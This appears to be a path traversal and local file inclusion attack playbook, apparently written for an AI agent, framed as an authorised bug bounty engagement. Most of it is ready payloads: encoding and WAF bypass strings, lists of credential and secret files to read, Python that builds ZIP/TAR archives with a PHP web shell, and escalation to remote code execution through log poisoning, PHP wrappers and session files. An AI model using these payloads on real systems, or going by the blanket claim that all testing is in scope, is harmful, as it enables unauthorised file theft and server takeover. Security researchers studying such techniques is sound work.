# Path Traversal / Local File Inclusion — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **File Parameters** — file=, path=, page=, doc=, template=, include=, dir=, folder=, root=
2. **Download Endpoints** — /download?file=report.pdf, /export?name=data.csv
3. **Image/Avatar Loading** — /avatar?img=user.jpg, /thumb?src=photo.png
4. **Template Rendering** — template=header.html, layout=default, theme=dark
5. **Language/Locale Files** — lang=en, locale=fr_FR (loads translation files)
6. **Log Viewer** — /admin/logs?file=access.log, /debug?log=error
7. **Backup/Export** — /backup?name=db_dump, /restore?file=backup.tar
8. **Static Resource Loading** — /static?res=style.css, /assets?name=logo.png
9. **Include/Require** — Server-side includes from user-controlled path
10. **Archive Extraction** — ZIP/TAR upload with path traversal in filenames (Zip Slip)
11. **File Upload Filename** — Filename field in multipart upload: `../../shell.php`
12. **Config Loading** — config=production, env=staging (loads config files by name)
13. **Plugin/Module Loading** — plugin=analytics, module=payment (loads code by name)
14. **PDF/Report Generation** — Report template selection from filesystem

## Testing Methodology

### Step 1: Identify File-Referencing Parameters
```
file=, path=, page=, doc=, template=, include=, dir=, folder=, root=,
name=, resource=, src=, source=, dest=, target=, download=, export=,
import=, load=, read=, view=, show=, display=, fetch=, retrieve=,
content=, data=, conf=, config=, log=, backup=, lang=, locale=,
theme=, layout=, style=, module=, plugin=, ext=, type=, category=
```

Also check:
- Path segments in URL: `/api/files/{filename}`
- Multipart upload filename field
- JSON/XML body parameters referencing files
- Cookie values used in file paths

### Step 2: Basic Traversal Tests
```
../../../etc/passwd
../../../etc/hosts
../../../etc/shadow
..\..\..\..\windows\win.ini
..\..\..\..\windows\system32\drivers\etc\hosts
```

**Depth variations (try more levels):**
```
../etc/passwd
../../etc/passwd
../../../etc/passwd
../../../../etc/passwd
../../../../../etc/passwd
../../../../../../etc/passwd
../../../../../../../etc/passwd
../../../../../../../../etc/passwd
```

### Step 3: Encoding Bypass Techniques

**URL encoding:**
```
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
%2e%2e/%2e%2e/%2e%2e/etc/passwd
..%2f..%2f..%2fetc%2fpasswd
..%2f..%2f..%2f..%2f..%2fetc%2fpasswd
```

**Double URL encoding:**
```
%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd
..%252f..%252f..%252fetc%252fpasswd
```

**Unicode / UTF-8 overlong encoding:**
```
..%c0%af..%c0%af..%c0%afetc%c0%afpasswd
..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd
..%c1%9c..%c1%9c..%c1%9cetc%c1%9cpasswd
%uff0e%uff0e%u2215%uff0e%uff0e%u2215etc%u2215passwd
```

**Null byte injection (PHP < 5.3.4, older systems):**
```
../../../etc/passwd%00
../../../etc/passwd%00.jpg
../../../etc/passwd%00.png
../../../etc/passwd\0.html
```

**Double dot bypass:**
```
....//....//....//etc/passwd
..../....//....//etc/passwd
....\/....\/....\/etc/passwd
....\\....\\....\\etc\\passwd
```

**Path truncation (Windows, older systems):**
```
../../../etc/passwd............................[256+ chars]
../../../etc/passwd/./././././././.[repeat]
```

**Backslash variants (Windows):**
```
..\..\..\etc\passwd
..\..\..\..\windows\win.ini
..%5c..%5c..%5cetc%5cpasswd
..%255c..%255c..%255cetc%255cpasswd
```

**Mixed separator bypass:**
```
..\/..\/..\/etc/passwd
../..\/..\/etc/passwd
..\/../..\/../etc/passwd
```

### Step 4: Absolute Path Tests (when prefix is stripped)
```
/etc/passwd
/etc/shadow
/etc/hostname
/proc/self/environ
/proc/self/cmdline
/proc/self/fd/0
/proc/version
/proc/net/tcp
C:\windows\win.ini
C:\windows\system32\drivers\etc\hosts
C:\inetpub\wwwroot\web.config
```

### Step 5: Interesting Target Files

**Linux — credentials and configuration:**
```
/etc/passwd
/etc/shadow
/etc/hosts
/etc/hostname
/etc/crontab
/etc/apache2/apache2.conf
/etc/nginx/nginx.conf
/etc/nginx/sites-enabled/default
/etc/mysql/my.cnf
/etc/postgresql/pg_hba.conf
/etc/ssh/sshd_config
/etc/redis/redis.conf
/root/.ssh/authorized_keys
/root/.ssh/id_rsa
/root/.bash_history
/home/*/.ssh/id_rsa
/home/*/.bash_history
/var/log/auth.log
/var/log/apache2/access.log
/var/log/nginx/access.log
```

**Linux — application secrets:**
```
/proc/self/environ    (environment variables — may contain API keys)
/proc/self/cmdline    (command line args — may contain passwords)
/proc/self/cwd/       (symlink to current working directory)
/proc/self/fd/        (open file descriptors)
/proc/self/maps       (memory map — leak ASLR)
/proc/self/status     (process info)
/proc/net/tcp         (open connections)
/proc/net/fib_trie    (internal IP ranges)
```

**Application config files:**
```
.env
.env.local
.env.production
config/database.yml
config/secrets.yml
wp-config.php
configuration.php (Joomla)
config.php
settings.py
application.properties
application.yml
appsettings.json
web.config
.htaccess
.htpasswd
```

**Windows targets:**
```
C:\windows\win.ini
C:\windows\system32\drivers\etc\hosts
C:\windows\system.ini
C:\windows\debug\netsetup.log
C:\windows\repair\sam
C:\inetpub\wwwroot\web.config
C:\inetpub\logs\logfiles
```

### Step 6: Traversal in File Upload (Zip Slip)

**Zip Slip — path traversal via archive filenames:**
```python
import zipfile
import io

# Create malicious ZIP with traversal in filename
zip_buffer = io.BytesIO()
with zipfile.ZipFile(zip_buffer, 'w') as zf:
    zf.writestr('../../../../../../tmp/evil.txt', 'proof of concept')
    zf.writestr('../../../app/static/shell.php', '<?php system($_GET["cmd"]); ?>')

with open('malicious.zip', 'wb') as f:
    f.write(zip_buffer.getvalue())
```

**Tar Slip variant:**
```python
import tarfile
import io

tar_buffer = io.BytesIO()
with tarfile.open(fileobj=tar_buffer, mode='w:gz') as tf:
    info = tarfile.TarInfo(name='../../../../../../tmp/evil.txt')
    data = b'proof of concept'
    info.size = len(data)
    tf.addfile(info, io.BytesIO(data))
```

**Symlink attack in ZIP:**
```bash
# Create symlink inside ZIP pointing to sensitive file
ln -s /etc/passwd evil_link
zip --symlinks malicious.zip evil_link
# When extracted, evil_link → /etc/passwd
```

### Step 7: LFI to RCE Escalation

**Log poisoning (Apache/Nginx):**
```
1. Send request with PHP payload in User-Agent:
   User-Agent: <?php system($_GET['cmd']); ?>
2. Include the log file:
   file=../../../var/log/apache2/access.log&cmd=id
```

**PHP wrappers (when LFI exists in PHP):**
```
# Read source code (base64 encoded)
file=php://filter/convert.base64-encode/resource=index.php
file=php://filter/read=string.rot13/resource=config.php

# Execute code via input
file=php://input
POST body: <?php system('id'); ?>

# Data wrapper
file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=

# Expect wrapper
file=expect://id

# Phar deserialization
file=phar:///tmp/uploaded.phar/test.txt
```

**Session file inclusion:**
```
1. Set controllable session data (e.g., username = <?php system('id'); ?>)
2. Include session file:
   file=../../../tmp/sess_[SESSION_ID]
   file=../../../var/lib/php/sessions/sess_[SESSION_ID]
```

**/proc/self/environ injection:**
```
1. Set payload in User-Agent or other header
2. Include /proc/self/environ (shows all env vars including headers)
   file=../../../proc/self/environ
```

**/proc/self/fd leak:**
```
# Iterate file descriptors to find open log files
file=../../../proc/self/fd/0
file=../../../proc/self/fd/1
file=../../../proc/self/fd/2
...through fd/20
```

## Bypass Techniques

**Filter bypass when ../ is stripped:**
```
....// → after stripping ../ becomes ../
....\/
..../
....\\
```

**Filter bypass when path is canonicalized:**
```
/var/www/html/../../../etc/passwd
/var/www/html/images/../../../etc/passwd
(prepend valid base path before traversal)
```

**Extension enforcement bypass:**
```
# If .php is appended automatically:
../../../etc/passwd%00        (null byte — older systems)
../../../etc/passwd/.         (dot at end)
../../../etc/passwd/./        (self-reference)
../../../etc/passwd%0a        (newline)

# PHP < 5.3: path truncation at 4096 chars
../../../etc/passwd/././././[repeat to 4096]
```

**WAF bypass patterns:**
```
# Obfuscation
/..;/..;/..;/etc/passwd      (Tomcat path parameter)
..%00/..%00/..%00/etc/passwd  (null in path segments)
.\\./.\\./.\\.//etc/passwd    (mixed separators)

# Case variation (Windows)
..\..\..\..\WINDOWS\win.ini
..\..\..\..\Windows\Win.ini
```

## Writeup-Sourced Techniques

### Jenkins Arbitrary File Read CVE-2024-23897 (from Ahmed Sherif)
```
# Jenkins CLI arg file read via @-syntax
# Any argument starting with @ reads from file
java -jar jenkins-cli.jar connect-node @/etc/passwd
# Server reads file and includes in error message
# Chain: read credentials.xml → decrypt → admin access → RCE
```

### Ghostscript OCR Device Abuse CVE-2024-29511 (from Codean Labs)
```
# Ghostscript OCR device allows file read/write
# Bypass -dSAFER sandbox via OCR device
# Read arbitrary files, write to controlled locations
# Target: any app processing PDFs/PostScript with Ghostscript
```

### URL Parser Differential CVE-2023-38633 (from Canva Engineering)
```
# Different URL parsers interpret same URL differently
# librsvg SVG rendering: parser disagreement on file:// URLs
# xi:include with file:// href parsed differently by libxml2 vs glib
# Pattern: find two URL parsers, craft URL one allows but other resolves dangerously
```

### Zip Slip in Drupal H5P Module (from Karma(In)Security)
```
# Archive extraction without path sanitization
# Upload zip with entries like: ../../../etc/cron.d/evil
# Server extracts to web root → webshell
# Check any feature accepting zip/tar/archive uploads
```

### VSCode Extension Escape (from Trail of Bits)
```
# Webview localResourceRoots bypass
# Small URL parsing differences between browser and VS Code
# Path traversal beyond intended resource scope
# Read files anywhere on system from restricted Webview
```

### Client-Side Path Traversal (CSPT)
```
# API calls constructed from client-side URL parameters
# If frontend builds API path from user input:
# GET /api/files/{param} where param = ../../admin/secrets
# Chain with CSRF: CSPT2CSRF (Doyensec research)
```

### GitHub Repository Leak via Snyk Code (from writeup)
```
# Path traversal in Snyk's GitHub API integration
# Change underlying GitHub API call to access private repos
# ../../../../owner/private-repo/contents/secrets.yml
# Platform integration vulnerabilities
```

## References
- 76 path traversal writeups catalogued ($900-$2,000 bounties)
- Zip Slip vulnerability (Snyk research, CVE-2018-1002200)
- Jenkins CVE-2024-23897 arbitrary file read (Ahmed Sherif)
- Ghostscript OCR device CVE-2024-29511 (Codean Labs)
- URL parser differential CVE-2023-38633 (Canva Engineering)
- Oracle Retail Xstore pre-auth path traversal
- SourceForge arbitrary file read to RCE (Sonar)
- Drupal H5P Zip Slip (Karma(In)Security)
- VSCode extension escape (Trail of Bits)
- Snyk Code GitHub repo leak
- Jenkins to full access via limited file read
- ReCrystallize Server path traversal (SensePost)
- Payara Platform path traversal (SEC Consult)
- LibreOffice arbitrary file write CVE-2023-1883
- VxWorks tarExtract traversal CVE-2023-38346 (Pentagrid)
- Client-Side Path Traversal to CSRF (Doyensec CSPT2CSRF)
